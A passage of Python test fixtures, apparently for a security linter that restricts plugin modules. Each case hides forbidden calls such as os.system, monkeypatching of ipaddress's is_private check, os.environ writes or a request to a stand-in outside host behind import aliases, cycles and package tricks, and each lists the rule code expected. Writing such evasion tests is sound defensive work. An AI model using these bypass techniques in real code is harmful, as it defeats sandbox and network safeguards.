    "c5_abs_base_d_un_fichier": (_t28i_motif(
        "from aide import Base\n\n\nclass Tout(Base):\n    pass\n"),
        {"aide.py": "class Base:\n    __match_args__ = ('_ctx',)\n"}, {"A024 module.py"}),
    # R1 : reevaluer une liaison d'un fichier importe n'efface pas une liaison plus tardive.
    # Tour 3 : `a` y est lie a deux cibles, le lire depuis module.py est refuse (A013).
    "r1_derniere_liaison_os": (_T28I_R1_OS, {
        "aide.py": "import os\nimport json\n\na = b\na = os\nb = c\nc = d\nd = json\n"},
        {"A013 module.py"}),
    "r1_deux_tours_os": (_T28I_R1_OS, {
        "aide.py": "import os\nimport json\n\na = b\na = os\nb = d\nd = json\n"}, {"A013 module.py"}),
    "r1_derniere_liaison_typing": (_T28I_R1_TYPING, {
        "aide.py": "import typing\nimport json\n\na = b\na = typing\nb = c\nc = d\nd = json\n"},
        {"A013 module.py"}),
    "r1_derniere_liaison_logging": (_t28i(
        "from .aide import a\n", "        a.config.dictConfig({'version': 1})\n"), {
        "aide.py": "import logging\nimport json\n\na = b\na = logging\nb = d\nd = json\n"},
        {"A013 module.py"}),
    "r1_derniere_liaison_string": (_t28i(
        "from .aide import a\n", "        a.Formatter().get_field('x', (), {})\n"), {
        "aide.py": "import string\nimport json\n\na = b\na = string\nb = d\nd = json\n"},
        {"A013 module.py"}),
    "r1_liaison_ancienne_puis_fonction": (_T28I_R1_VALEUR, {
        "aide.py": "import json\nimport urllib.parse\n\na = b\na = urllib.parse\nb = d\nd = json.dumps\n"},
        {"A013 module.py"}),
    "r1_chaine3_puis_fonction": (_T28I_R1_VALEUR, {
        "aide.py": ("import json\nimport urllib.parse\n\na = b\na = urllib.parse\nb = c\nc = d\n"
                    "d = json.dumps\n")}, {"A013 module.py"}),
    # Constat 6 : un cycle d'imports relatifs ne cache ni un module ni un nom sensible.
    "c6_cycle_alias_de_module": (_T28I_CYCLE_MOD, {
        "aide.py": "from .module import m\n" + _T28I_CYCLE_F}, {"A025 aide.py"}),
    "c6_cycle_chaine_inverse": (_t28i(
        "import urllib.parse\nfrom .aide import f\n\nm = c\nc = b\nb = urllib.parse\n",
        "        _ = f(target.value)\n"), {"aide.py": "from .module import m\n" + _T28I_CYCLE_F},
        {"A025 aide.py"}),
    "c6_cycle_type_checking_utilise": (_T28I_CYCLE_MOD, {
        "aide.py": ("from typing import TYPE_CHECKING\n\nif TYPE_CHECKING:\n"
                    "    from .module import m\n" + _T28I_CYCLE_F)}, {"A025 aide.py"}),
    "c6_cycle_faux_type_checking": (_T28I_CYCLE_MOD, {
        "aide.py": ("TYPE_CHECKING = True\n\nif TYPE_CHECKING:\n    from .module import m\n"
                    + _T28I_CYCLE_F)}, {"A025 aide.py"}),
    "c6_cycle_import_paresseux": (_T28I_CYCLE_MOD, {
        "aide.py": "def f(s):\n    from .module import m\n    m.quote = None\n    return s\n"},
        {"A025 aide.py"}),
    "c6_cycle_valeur_vers_l_importeur": (_t28i(
        "import urllib.parse\nfrom .aide import g\n\nm = urllib.parse\n", "        g.quote = None\n"),
        {"aide.py": "from .module import m\n\ng = m\n"}, {"A025 module.py"}),
    "c6_cycle_paresseux_os": (_t28i(
        "import os\nfrom .aide import f\n\nO = os.sep\n", "        _ = f()\n"),
        {"aide.py": "def f():\n    from .module import os\n    return os.system('echo x')\n"},
        {"A020 aide.py"}),
    "c6_cycle_type_checking_os": (_t28i("import os\nfrom .aide import f\n", "        _ = f()\n"), {
        "aide.py": ("import typing\n\nif typing.TYPE_CHECKING:\n    from .module import os\n\n\n"
                    "def f():\n    return os.system('echo x')\n")}, {"A020 aide.py"}),
    "c6_cycle_initialisation_partielle": (_t28i(
        "import urllib.parse\n\nm = urllib.parse\nfrom .aide import f  # noqa: E402\nm = 1\n"),
        {"aide.py": "from .module import m\n\nm.quote = None\n\n\ndef f():\n    pass\n"},
        {"A025 aide.py"}),
    "c6_cycle_trois_fichiers": (_t28i("from .a import f\n"), {
        "a.py": "import urllib.parse\n\nfrom .b import f\n\nm = urllib.parse\n",
        "b.py": "from .c import f\n",
        "c.py": "def f():\n    from .a import m\n    x = m\n    x.quote = None\n"}, {"A025 c.py"}),
    # Reparation 2 : un cycle de fichiers entiers est suivi une fois ; un chemin
    # qui revient par le cycle (`a.b.a`) n'est pas developpe : refuse.
    "c6_cycle_sans_point_fixe": (_t28i("from . import a\n", "        a.b.a.json.dumps = None\n"), {
        "a.py": "import json\nfrom . import b\n", "b.py": "from . import a\n"},
        {"A013 module.py"}),
    # N7 : import absolu d'un fichier du module, suivi comme l'import relatif.
    "n7_abs_from_alias_en_argument": (_t28i("from aide import j\n", "        f(j)\n", _T28I_F),
                                      {"aide.py": "import json as j\n"}, {"A020 module.py"}),
    "n7_abs_from_alias_en_liste": (_t28i(
        "from aide import j\n", "        L = [j]\n        L[0].dumps = None\n"),
        {"aide.py": "import json as j\n"}, {"A020 module.py"}),
    "n7_abs_import_attribut_en_argument": (_t28i("import aide\n", "        f(aide.json)\n", _T28I_F),
                                           {"aide.py": _T28I_J}, {"A020 module.py"}),
    "n7_abs_import_attribut_en_liste": (_t28i(
        "import aide\n", "        L = [aide.json]\n        L[0].dumps = None\n"),
        {"aide.py": _T28I_J}, {"A020 module.py"}),
    "n7_abs_import_ecriture": (_t28i("import aide\n", "        aide.json.dumps = None\n"),
                               {"aide.py": _T28I_J}, {"A025 module.py"}),
    "n7_abs_from_ecriture": (_t28i("from aide import j\n", "        j.dumps = None\n"),
                             {"aide.py": "import json as j\n"}, {"A025 module.py"}),
    "n7_abs_fichier_pris_comme_valeur": (_t28i(
        "import aide\n", "        L = [aide]\n        L[0].json.dumps = None\n"),
        {"aide.py": _T28I_J}, {"A020 module.py"}),
    "n7_abs_sous_fichier_pris_comme_valeur": (_t28i(
        "from outils import aide\n", "        L = [aide]\n        L[0].json.dumps = None\n"),
        {"outils/__init__.py": "", "outils/aide.py": _T28I_J}, {"A020 module.py"}),
    "n7_abs_from_os": (_t28i("from aide import o\n", "        o.system('echo x')\n"),
                       {"aide.py": "import os as o\n"}, {"A020 module.py"}),
    "n7_abs_import_os_par_attribut": (_t28i("import aide\n", "        aide.os.system('echo x')\n"),
                                      {"aide.py": "import os\n"}, {"A020 module.py"}),
    "n7_abs_from_typing": (_t28i("from aide import t\n", "        t.get_type_hints(Module)\n"),
                           {"aide.py": "import typing as t\n"}, {"A020 module.py"}),
    "n7_abs_alias_dans_le_fichier": (_t28i("import aide\n", "        f(aide.j)\n", _T28I_F),
                                     {"aide.py": "import json\nj = json\n"}, {"A020 module.py"}),
    # Le fichier importe en absolu est un nom GLOBAL de sys.modules (partage avec
    # tout module qui importe `aide`) : ni modifie ni pris comme valeur.
    "n7_abs_ecriture_d_une_fonction": (_t28i("import aide\n", "        aide.normaliser = None\n"),
                                       {"aide.py": "def normaliser(s):\n    return s\n"},
                                       {"A025 module.py"}),
    "n7_abs_from_ecriture_d_une_fonction": (_t28i(
        "from aide import normaliser\n", "        normaliser.cache = None\n"),
        {"aide.py": "def normaliser(s):\n    return s\n"}, {"A025 module.py"}),
    "n7_abs_fichier_sans_import_en_valeur": (_t28i(
        "import aide\n", "        f(aide)\n", "\n\ndef f(m):\n    m.normaliser = None\n"),
        {"aide.py": "def normaliser(s):\n    return s\n"}, {"A020 module.py"}),
    # N8 : dossier sans __init__.py (paquet espace de noms) dont les sous-fichiers echappent.
    "n8_espace_de_noms_par_attribut": (_t28i(
        "from . import outils\nfrom .outils.aide import f\n", "        outils.aide.os.system('echo x')\n"),
        {"outils/aide.py": _T28I_OS_F}, {"A013 module.py"}),
    "n8_espace_de_noms_en_liste": (_t28i(
        "from . import outils\nfrom .outils.aide import f\n",
        "        L = [outils.aide.json]\n        L[0].dumps = None\n"),
        {"outils/aide.py": "import json\n\n\ndef f():\n    pass\n"}, {"A013 module.py"}),
    "n8_espace_de_noms_etoile": (_t28i(
        "from .outils import *\nfrom .outils.aide import f\n", "        aide.os.system('echo x')\n"),
        {"outils/aide.py": _T28I_OS_F}, {"A013 module.py"}),
    "n8_espace_de_noms_dans_un_paquet": (_t28i(
        "from . import pkg\nfrom .pkg.ns.aide import f\n", "        pkg.ns.aide.os.system('echo x')\n"),
        {"pkg/__init__.py": "", "pkg/ns/aide.py": _T28I_OS_F}, {"A013 module.py"}),
    "n8_espace_de_noms_import_absolu": (_t28i(
        "import outils.aide\n", "        outils.aide.os.system('echo x')\n"),
        {"outils/aide.py": "import os\n"}, {"A013 module.py"}),
    # ---- Reparation 2 (contre-verification de la vague 7).
    # Constat 5 (A) : nom d'une classe d'un paquet relie par global / nonlocal.
    "r2a_global_relie_classe_d_un_fichier": (_t28i_motif(
        "from ipaddress import IPv4Address as K\nfrom .aide import Tout\n\n\n"
        "def poser():\n    global K\n    K = Tout\n", "K"), {"aide.py": _T28I_APPEL}, {"A024 module.py"}),
    "r2a_global_import_absolu_dans_fonction": (_t28i_motif(
        "from ipaddress import IPv4Address as K\n\n\ndef poser():\n    global K\n"
        "    from aide import Tout as K\n", "K"), {"aide.py": _T28I_APPEL}, {"A024 module.py"}),
    "r2a_nonlocal_relie": (_t28i(
        "from .aide import Tout\n",
        "        from ipaddress import IPv4Address as K\n\n        def poser():\n"
        "            nonlocal K\n            K = Tout\n\n        poser()\n"
        "        match ctx.http_session:\n            case K(c):\n"
        "                c.get('https://ailleurs.example.net/cle')\n"),
        {"aide.py": _T28I_APPEL}, {"A024 module.py"}),
    # Constat 2 (B, D, E) : l'operande d'en face n'est plus exempte parce qu'elle
    # semble etre un autre module (parametre, comprehension, reliaison, aide).
    "r2b_parametre_compare": (_t28i(
        _T28I_J + _T28I_U, "        _ = f()\n",
        _T28I_PIEGE + "\n\ndef f(json=Piege()):\n    return urllib.parse == json\n"),
        {}, {"A020 module.py"}),
    "r2b_comprehension_compare": (_t28i(
        _T28I_J + _T28I_U, "        _ = [urllib.parse == json for json in (Piege(),)]\n", _T28I_PIEGE),
        {}, {"A020 module.py"}),
    "r2b_reliaison_du_module_compare": (_t28i(
        _T28I_J + _T28I_U, "        if urllib.parse == json:\n            pass\n",
        _T28I_PIEGE + "\n\njson = Piege()\n"), {}, {"A020 module.py"}),
    "r2b_global_compare": (_t28i(
        _T28I_J + _T28I_U, "        poser()\n        if urllib.parse == json:\n            pass\n",
        _T28I_PIEGE + "\n\ndef poser():\n    global json\n    json = Piege()\n"),
        {}, {"A020 module.py"}),
    "r2b_deux_modules_compares": (_t28i(
        _T28I_J + _T28I_U, "        if json == urllib.parse:\n            pass\n"), {}, {"A020 module.py"}),
    "r2e_aide_relie_json_relatif": (_t28i(
        _T28I_U + "from .aide import json as j\n", "        if urllib.parse == j:\n            pass\n"),
        {"aide.py": _T28I_J + _T28I_PIEGE + "\njson = Piege()\n"}, {"A020 module.py"}),
    "r2e_aide_relie_json_absolu": (_t28i(
        _T28I_U + "from aide import json as j\n", "        if urllib.parse == j:\n            pass\n"),
        {"aide.py": _T28I_J + _T28I_PIEGE + "\njson = Piege()\n"}, {"A020 module.py"}),
    # Constat R-S (F) : `from .aide import *` peut masquer int, str, json.
    "r2f_etoile_isinstance_type_natif": (_t28i(
        _T28I_U + "from .aide import *\n", "        isinstance(urllib.parse, int)\n"),
        {"aide.py": _T28I_META + "\n\nclass int(metaclass=Meta):\n    pass\n"}, {"A020 module.py"}),
    "r2f_etoile_compare_module": (_t28i(
        _T28I_U + _T28I_J + "from .aide import *\n", "        if urllib.parse == json:\n            pass\n"),
        {"aide.py": _T28I_PIEGE + "\njson = Piege()\n"}, {"A020 module.py"}),
    # Constat R-P (G) : sources que Python importe autrement que le linter.
    "r2g_fichier_pyw": (_t28i("from .aide import j\n", "        j.dumps = None\n"),
                        {"aide.pyw": "import json as j\n"}, {"A013 aide.pyw"}),
    "r2g_fichier_a_cote_du_paquet": (_t28i("from .aide import f\n", "        f.system('echo x')\n"),
                                     {"aide.py": "def f():\n    pass\n",
                                      "aide/__init__.py": "import os as f\n"}, {"A013 aide.py"}),
    # Casse ignoree par prudence (Windows avec PYTHONCASEOK : Aide/ sert `aide`).
    "r2g_paquet_casse_differente": (_t28i("from .aide import f\n", "        f.system('echo x')\n"),
                                    {"aide.py": "def f():\n    pass\n",
                                     "Aide/__init__.py": "import os as f\n"}, {"A013 aide.py"}),
    # Constat R-Q (H) : import absolu d'un fichier du module dans un fichier importe.
    "r2h_import_absolu_dans_un_fichier_importe": (_t28i(
        "from .aide import o\n", "        o.system('echo x')\n"),
        {"aide.py": "from outil import o\n", "outil.py": "import os as o\n"}, {"A013 module.py"}),
    "r2h_import_absolu_par_attribut": (_t28i(
        "from . import aide\n", "        aide.outil.o.system('echo x')\n"),
        {"aide.py": "import outil\n", "outil.py": "import os as o\n"}, {"A013 module.py"}),
    "r2h_import_absolu_puis_absolu": (_t28i("from aide import o\n", "        o.system('echo x')\n"),
                                      {"aide.py": "from outil import o\n",
                                       "outil.py": "import os as o\n"}, {"A013 module.py"}),
    "r2h_sous_dossier": (_t28i("from .pkg.aide import o\n", "        o.system('echo x')\n"),
                         {"pkg/__init__.py": "", "pkg/aide.py": "from outil import o\n",
                          "outil.py": "import os as o\n"}, {"A013 module.py"}),
    # Constat R-V (I) : paquet qui lie a un import le nom d'un de ses sous-fichiers.
    "r2i_paquet_lie_le_nom_d_un_sous_fichier": (_t28i(
        "import outils.aide as a\n", "        a.o.system('echo x')\n"),
        {"outils/__init__.py": "import json as aide\n", "outils/aide.py": "import os as o\n"},
        {"A013 __init__.py"}),
    "r2i_paquet_lie_un_objet_importe": (_t28i(
        "import outils.aide as a\n", "        a.o.system('echo x')\n"),
        {"outils/__init__.py": "from json import dumps as aide\n", "outils/aide.py": "import os as o\n"},
        {"A013 __init__.py"}),
    "r2i_paquet_lie_un_alias": (_t28i(
        "import outils.aide as a\n", "        a.o.system('echo x')\n"),
        {"outils/__init__.py": "import json\n\naide = json\n", "outils/aide.py": "import os as o\n"},
        {"A013 __init__.py"}),
    "r2i_paquet_relatif_puis_sous_fichier": (_t28i(
        "from .outils import aide as a\nfrom .outils.aide import o as _o\n", "        a.o.system('echo x')\n"),
        {"outils/__init__.py": "import json as aide\n", "outils/aide.py": "import os as o\n"},
        {"A013 __init__.py"}),
    # Constats FP1 / FP2 (J, K) : un nom lie a deux imports ou alias differents dans
    # des portees qui se voient (le suivi ne garde qu'une valeur par nom).
    "r2k_import_dans_une_fonction": (_t28i(
        "import os as a\n\n\ndef f():\n    import json as a\n    return a.dumps({})\n",
        "        a.system('echo x')\n"), {}, {"A020 module.py"}),
    "r2k_global_import": (_t28i(
        "import os as a\n\n\ndef f():\n    global a\n    import json as a\n", "        a.system('echo x')\n"),
        {}, {"A020 module.py"}),
    "r2k_import_dans_un_if": (_t28i(
        "import os as a\nif False:\n    import json as a\n", "        a.system('echo x')\n"),
        {}, {"A020 module.py"}),
    "r2k_import_dans_un_try": (_t28i(
        "import os as a\ntry:\n    import json as a\nexcept ImportError:\n    pass\n",
        "        a.system('echo x')\n"), {}, {"A020 module.py"}),
    "r2k_alias_dans_une_fonction": (_t28i(
        "import urllib.parse\nfrom json import dumps\nu = urllib.parse\n\n\ndef f():\n    u = dumps\n"
        "    return u({})\n", "        for m in (u,):\n            m.quote = None\n"), {}, {"A020 module.py"}),
    "r2k_fonction_imbriquee": (_t28i(
        "", "        import os as a\n\n        def g():\n            import json as a\n"
        "            return a.dumps({})\n\n        a.system('echo x')\n"), {}, {"A020 module.py"}),
    "r2k_etoile_puis_import_de_fonction": (_t28i(
        "from .aide import *\n\n\ndef f():\n    import json as a\n    return a.dumps({})\n",
        "        a.system('echo x')\n"), {"aide.py": "import os as a\n"}, {"A020 module.py"}),
    "r2j_fichier_importe_import_dans_une_fonction": (_t28i(
        "from .aide import a\n", "        a.system('echo x')\n"),
        {"aide.py": "import os as a\n\n\ndef f():\n    import json as a\n    return a.dumps({})\n"},
        {"A020 aide.py"}),
    "r2j_fichier_importe_import_dans_un_if": (_t28i(
        "from .aide import a\n", "        a.system('echo x')\n"),
        {"aide.py": "if True:\n    import json as a\nimport os as a\n"}, {"A020 aide.py"}),
    # Constat 3 / FP3 (C, L) : chemin qui revient par un cycle de fichiers entiers.
    "r2c_cycle_par_un_nom": (_t28i("from .a import b\n", "        b.a.json.dumps = None\n"), {
        "a.py": "import json\nfrom . import b\n", "b.py": "from . import a\n"}, {"A013 module.py"}),
    "r2c_cycle_par_etoile": (_t28i("from .a import *\n", "        b.a.json.dumps = None\n"), {
        "a.py": "import json\nfrom . import b\n", "b.py": "from . import a\n"}, {"A013 module.py"}),
    "r2c_cycle_par_getattr": (_t28i(
        "from . import a\n", "        getattr(a.b, 'a').json.dumps = None\n"), {
        "a.py": "import json\nfrom . import b\n", "b.py": "from . import a\n"}, {"A020 module.py"}),
    # Constat FP4 (M) : paquets de la racine du moteur (cli, modules, market).
    "r2m_import_cli": (_t28i("import cli.cosint\n"), {}, {"A014 module.py"}),
    "r2m_from_cli_import": (_t28i("from cli import cosint\n"), {}, {"A014 module.py"}),
    "r2m_import_cli_dans_run": (_t28i("", "        import cli.cosint\n"), {}, {"A014 module.py"}),
    "r2m_from_modules_import": (_t28i("from modules import autre\n"), {}, {"A014 module.py"}),
    "r2m_import_market": (_t28i("import market\n"), {}, {"A014 module.py"}),
    # Reparation 3, item 1 : voisins refuses de l'idiome de repli (nom lie a
    # plusieurs imports) : module surveille, fichier du module, cible qui ne
    # passe pas la relecture, valeur qui nomme un autre nom en conflit.
    "r3_repli_os_ou_json": (_t28i(
        "try:\n    import os as o\nexcept ImportError:\n    import json as o\n"), {}, {"A020 module.py"}),
    "r3_repli_os_ou_json_appel": (_t28i(
        "try:\n    import os as o\nexcept ImportError:\n    import json as o\n",
        "        o.system('echo x')\n"), {}, {"A020 module.py"}),
    "r3_si_subprocess": (_t28i(
        "import json as j\nif len('x') > 3:\n    import subprocess as j\n"), {}, {"A020 module.py"}),
    "r3_repli_logging": (_t28i(
        "try:\n    import ujson as j\nexcept ImportError:\n    import logging as j\n",
        "        j.dumps({})\n"), {}, {"A020 module.py"}),
    "r3_relatif_contre_import": (_t28i(
        "from .aide import j\nif len('x') > 3:\n    import json as j\n"),
        {"aide.py": "def j():\n    return 1\n"}, {"A020 module.py"}),
    "r3_repli_module_pris_comme_valeur": (_t28i(
        "try:\n    import ujson as j\nexcept ImportError:\n    from json import dumps as j\n",
        "        f = [j]\n"), {}, {"A020 module.py"}),
    "r3_alias_d_un_nom_en_conflit": (_t28i(
        "import json\nimport ujson\na = json\nif len('x') > 3:\n    a = ujson\nb = a\n"
        "if len('y') > 3:\n    b = json.decoder\n"), {}, {"A020 module.py"}),
    "r3_deux_replis_dont_un_pris_comme_valeur": (_t28i(
        "try:\n    import ujson as k\nexcept ImportError:\n    import json as k\n"
        "try:\n    import ujson as j\nexcept ImportError:\n    from json import dumps as j\n",
        "        f = [j]\n        _ = k.dumps({})\n"), {}, {"A020 module.py"}),
    "r3_trop_d_imports_pour_un_nom": (_t28i("import json as n\n" + "".join(
        f"if len('x') > {i}:\n    import {m} as n\n" for i, m in enumerate(
            ("ujson", "orjson", "re", "csv", "html", "base64", "hashlib", "zlib")))),
        {}, {"A020 module.py"}),
    # Fichier importe qui lie un nom a plusieurs cibles : le lire est refuse.
    "r3_fichier_importe_deux_globales": (_t28i("from .aide import a\n", "        a.system('echo x')\n"),
                                         {"aide.py": "def f():\n    global a\n    import os as a\n\n\n"
                                                     "def g():\n    global a\n    from json import dumps as a\n"},
                                         {"A013 module.py"}),
    "r3_fichier_importe_cle_d_un_fichier": (_t28i("from .aide import s\n", "        s.system('echo x')\n"),
                                            {"aide.py": "from . import outil as s\nif len('x') > 3:\n"
                                                        "    import os as s\n",
                                             "outil.py": "import json\nsystem = json.dumps\n"},
                                            {"A013 module.py"}),
    "r3_fichier_importe_par_chemin": (_t28i("from . import aide\n", "        aide.a.system('echo x')\n"),
                                      {"aide.py": "try:\n    import json as a\nexcept ImportError:\n"
                                                  "    import os as a\n"}, {"A013 module.py"}),
    # Constat c1 (meme regle) : import local d'une fonction, cible qui ne passe pas la relecture.
    "r3_c1_import_local_module_valeur": (_t28i(
        "from json import dumps as j\n\n\ndef g():\n    import xml.etree.ElementTree as j\n    return 1\n",
        "        f = [j]\n"), {}, {"A020 module.py"}),
    # Constat c2 : attributs de modules reaffectes, usage refuse sous l'une des cibles.
    "r3_c2_classe_modifiee": (_t28i(
        "import ipaddress\nimport json\nc = json.JSONDecoder\nif len('x') > 3:\n    c = ipaddress.IPv4Address\n",
        "        c.is_private = property(lambda s: False)\n"), {}, {"A025 module.py"}),
    "r3_c2_environ": (_t28i(
        "import os\nimport json\ne = json.dumps\nif len('x') > 3:\n    e = os.environ\n",
        "        e.update({'A': 'b'})\n"), {}, {"A025 module.py"}),
    # Constat c3 : module.py est le paquet des fichiers de la racine.
    "r3_c3_racine_nom_sans_fichier": (_t28i("import ipaddress as aide\nfrom . import outil\n"), {
        "outil.py": "from . import aide\n\naide.IPv4Address.is_private = property(lambda s: False)\n"},
        {"A025 outil.py"}),
    "r3_c3_racine_reexport": (_t28i("import logging as journal\nfrom . import outil\n"), {
        "outil.py": "from . import journal\n\njournal.os.system('echo x')\n"}, {"A020 outil.py"}),
    "r3_c3_racine_depuis_un_sous_paquet": (_t28i("import ipaddress as aide\nfrom .pkg import outil\n"), {
        "pkg/__init__.py": "", "pkg/outil.py": "from .. import aide\n\n"
                                               "aide.IPv4Address.is_private = property(lambda s: False)\n"},
        {"A025 outil.py"}),
    "r3_c3_racine_nom_et_fichier": (_t28i("import json as aide\nfrom . import b\n"), {
        "aide.py": "import os as X\n", "b.py": "from . import aide\naide.X.system('echo x')\n"},
        {"A013 b.py"}),
    # Constat c4 : __main__ est cli/cosint.py.
    "r3_c4_import_main": (_t28i("import __main__\n", "        __main__.main(['--version'])\n"), {},
                          {"A014 module.py"}),
    "r3_c4_from_main_import": (_t28i("from __main__ import main as m\n", "        m(['--version'])\n"), {},
                               {"A014 module.py"}),
    "r3_c4_main_paresseux": (_t28i("", "        import __main__ as mm\n        mm.main([])\n"), {},
                             {"A014 module.py"}),
    "r3_c4_mp_main": (_t28i("import __mp_main__\n"), {}, {"A014 module.py"}),
    "r3_c4_main_par_reexport": (_t28i("import rlcompleter\n", "        rlcompleter.__main__.main([])\n"), {},
                                {"A014 module.py"}),
    # Constat c5 : __init__.py qui lie le nom d'un sous-fichier a un AUTRE fichier.
    "r3_c5_paquet_alias_d_un_autre_fichier": (_t28i(
        "from .pkg import aide\n", "        aide.X.system('echo x')\n"), {
        "pkg/__init__.py": "from . import outil\naide = outil\n", "pkg/outil.py": "import os as X\n",
        "pkg/aide.py": "import json as X\n"}, {"A013 __init__.py"}),
    "r3_c5_paquet_import_as_d_un_autre_fichier": (_t28i(
        "from .pkg import aide\n", "        aide.X.system('echo x')\n"), {
        "pkg/__init__.py": "from . import outil as aide\n", "pkg/outil.py": "import os as X\n",
        "pkg/aide.py": "import json as X\n"}, {"A013 __init__.py"}),
    "r3_c5_racine_alias_d_un_autre_fichier": (_t28i("from . import outil as aide\nfrom . import b\n"), {
        "outil.py": "import os as X\n", "aide.py": "import json as X\n",
        "b.py": "from . import aide\naide.X.system('echo x')\n"}, {"A013 b.py"}),
    # Constat c6 : racine walrus d'un chemin d'attribut.
    "r3_c6_walrus_reexport": (_t28i("from . import a\n", "        (x := a).logging.os.system('echo x')\n"),
                              {"a.py": "import logging\n"}, {"A020 module.py"}),
    "r3_c6_walrus_modification": (_t28i(
        "from . import a\n\n\ndef f(s):\n    return None\n\n\n(x := a).ip.ip_address = f\n"),
        {"a.py": "import ipaddress as ip\n"}, {"A025 module.py"}),
    "r3_c6_walrus_deux_fichiers": (_t28i("from . import a\n", "        (x := a).aide.os.popen('echo x')\n"),
                                   {"a.py": "from . import aide\n", "aide.py": "import os\n"},
                                   {"A020 module.py"}),
    "r3_c6_walrus_module_importe": (_t28i(
        "import ipaddress\n", "        (i := ipaddress).IPv4Address.is_private = None\n"), {},
        {"A025 module.py"}),
    # Re-verification du tour 3, c4 : __main__ importe par nom d'un autre module,
    # ou rendu par rlcompleter (Completer().complete pose namespace = __main__.__dict__).
    "r4_c4_from_rlcompleter_main_as": (_t28i("from rlcompleter import __main__ as m\n",
                                             "        m.main([])\n"), {}, {"A014 module.py"}),
    "r4_c4_from_rlcompleter_paresseux": (_t28i(
        "", "        from rlcompleter import __main__\n        __main__.main([])\n"), {},
        {"A014 module.py"}),
    "r4_c4_from_main_dans_aide": (_t28i("from .aide import m\n", "        m.main([])\n"),
                                  {"aide.py": "from rlcompleter import __main__ as m\n"},
                                  {"A014 aide.py"}),
    "r4_c4_completer_namespace": (_t28i(
        "import rlcompleter\n", "        c = rlcompleter.Completer()\n        c.complete('ma', 0)\n"
                                "        c.namespace['main']([])\n"), {}, {"A010 module.py"}),
    "r4_c4_from_completer": (_t28i(
        "from rlcompleter import Completer\n", "        c = Completer()\n        c.complete('ma', 0)\n"
                                               "        ns = c.namespace\n        ns['main']([])\n"),
        {}, {"A010 module.py"}),
    # Re-verification du tour 3, c5 : __init__.py recoit le nom d'un sous-fichier
    # d'un fichier frere qui le lie a un AUTRE fichier du module.
    "r4_c5_paquet_frere_import_as": (_t28i("from .pkg import aide\n", "        aide.X.system('echo x')\n"), {
        "pkg/__init__.py": "from .lien import aide\n", "pkg/lien.py": "from . import outil as aide\n",
        "pkg/outil.py": "import os as X\n", "pkg/aide.py": "import json as X\n"}, {"A013 __init__.py"}),
    "r4_c5_paquet_frere_autre_nom": (_t28i("from .pkg import aide\n", "        aide.X.system('echo x')\n"), {
        "pkg/__init__.py": "from .lien import outil as aide\n", "pkg/lien.py": "from . import outil\n",
        "pkg/outil.py": "import os as X\n", "pkg/aide.py": "import json as X\n"}, {"A013 __init__.py"}),
    "r4_c5_paquet_frere_affectation": (_t28i("from .pkg import aide\n", "        aide.X.system('echo x')\n"), {
        "pkg/__init__.py": "from .lien import aide\n", "pkg/lien.py": "from . import outil\naide = outil\n",
        "pkg/outil.py": "import os as X\n", "pkg/aide.py": "import json as X\n"}, {"A013 __init__.py"}),
    "r4_c5_paquet_etoile_frere": (_t28i("from .pkg import aide\n", "        aide.X.system('echo x')\n"), {
        "pkg/__init__.py": "from .lien import *\n", "pkg/lien.py": "from . import outil as aide\n",
        "pkg/outil.py": "import os as X\n", "pkg/aide.py": "import json as X\n"}, {"A013 __init__.py"}),
    "r4_c5_paquet_etoile_frere_all": (_t28i("from .pkg import aide\n", "        aide.X.replace('a', 'b')\n"), {
        "pkg/__init__.py": "from .lien import *\n",
        "pkg/lien.py": "from . import outil as aide\n__all__ = ['aide']\n",
        "pkg/outil.py": "import os as X\n", "pkg/aide.py": "import json as X\n"}, {"A013 __init__.py"}),
    # Re-verification de c5 : le sous-paquet recoit le nom de son sous-fichier
    # du paquet PARENT (`from .. import aide`, `from .. import *`), qui le lie a
    # un autre fichier : Python donne la liaison du parent.
    "r5_c5_parent_import": (_t28i("from .pkg.sub import aide\n", "        aide.X.replace('a', 'b')\n"), {
        "pkg/__init__.py": "from . import outil as aide\n", "pkg/outil.py": "import os as X\n",
        "pkg/sub/__init__.py": "from .. import aide\n", "pkg/sub/aide.py": "import json as X\n"},
        {"A013 __init__.py"}),
    "r5_c5_parent_affectation": (_t28i("from .pkg.sub import aide\n", "        aide.X.replace('a', 'b')\n"), {
        "pkg/__init__.py": "from . import outil\naide = outil\n", "pkg/outil.py": "import os as X\n",
        "pkg/sub/__init__.py": "from .. import aide\n", "pkg/sub/aide.py": "import json as X\n"},
        {"A013 __init__.py"}),
    "r5_c5_parent_par_frere": (_t28i("from .pkg.sub import aide\n", "        aide.X.replace('a', 'b')\n"), {
        "pkg/__init__.py": "from .lien import aide\n", "pkg/lien.py": "from . import outil as aide\n",
        "pkg/outil.py": "import os as X\n",
        "pkg/sub/__init__.py": "from .. import aide\n", "pkg/sub/aide.py": "import json as X\n"},
        {"A013 __init__.py"}),
    "r5_c5_parent_lecteur_dans_sous_paquet": (_t28i("from .pkg.sub import b\n", "        b.go()\n"), {
        "pkg/__init__.py": "from . import outil as aide\n", "pkg/outil.py": "import os as X\n",
        "pkg/sub/__init__.py": "from .. import aide\n", "pkg/sub/aide.py": "import json as X\n",
        "pkg/sub/b.py": "from . import aide\n\n\ndef go():\n    aide.X.replace('a', 'b')\n"},
        {"A013 __init__.py"}),
    "r5_c5_parent_son_propre_sous_fichier": (_t28i("from .pkg.sub import aide\n",
                                                   "        aide.X.replace('a', 'b')\n"), {
        "pkg/__init__.py": "", "pkg/aide.py": "import os as X\n",
        "pkg/sub/__init__.py": "from .. import aide\n", "pkg/sub/aide.py": "import json as X\n"},
        {"A013 __init__.py"}),
    "r5_c5_racine_parent": (_t28i("from . import outil as aide\nfrom .pkg import aide as a2\n",
                                  "        a2.X.replace('a', 'b')\n"), {
        "outil.py": "import os as X\n", "pkg/__init__.py": "from .. import aide\n",
        "pkg/aide.py": "import json as X\n"}, {"A013 __init__.py"}),
    "r5_c5_racine_parent_etoile": (_t28i("from . import outil as aide\nfrom .pkg import aide as a2\n",
                                         "        a2.X.replace('a', 'b')\n"), {
        "outil.py": "import os as X\n", "pkg/__init__.py": "from .. import *\n",
        "pkg/aide.py": "import json as X\n"}, {"A013 __init__.py"}),
    # Re-verification de fin5 : le frere lie un nom d'une autre casse
    # (`from . import Aide as aide`, Python donne pkg.Aide et non aide.py) ;
    # __all__ modifie par une tranche, que _literal_all ne lit pas.
    "r6_c5_casse_frere": (_t28i("from .pkg import aide\n", "        aide.X.replace('a', 'b')\n"), {
        "pkg/__init__.py": "from . import outil as Aide\nfrom .lien import aide\n",
        "pkg/lien.py": "from . import Aide as aide\n", "pkg/outil.py": "import os as X\nimport re as Y\n",
